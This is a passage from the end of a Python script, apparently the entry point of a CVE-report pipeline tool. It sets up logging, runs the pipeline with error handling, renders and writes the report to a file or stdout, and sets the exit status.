            logging.FileHandler(_log_path, encoding="utf-8"),
            logging.StreamHandler(),
        ],
        format=_LOG_FMT,
        datefmt="%H:%M:%S",
        level=logging.INFO,
    )
    args = _parse_args()
    try:
        report = asyncio.run(run_pipeline(args))
    except KeyboardInterrupt:
        sys.exit("\nInterrupted.")
    except Exception as exc:
        log.error("Pipeline failed: %s", exc)
        if os.environ.get("CVE_PIPELINE_DEBUG"):
            traceback.print_exc()
        sys.exit(1)

    output = render_json(report) if args.format == "json" else render_text(report)

    if args.out:
        Path(args.out).write_text(output, encoding="utf-8")
        log.info("Report written to %s", args.out)
    else:
        try:
            sys.stdout.write(output + "\n")
            sys.stdout.flush()
        except (ValueError, OSError):
            # stdout may be closed when running hidden/redirected — write to stderr
            sys.stderr.write(output + "\n")

    has_errors = bool(report.errors) or bool(report.stages_failed)
    sys.exit(1 if has_errors else 0)


if __name__ == "__main__":
    main()
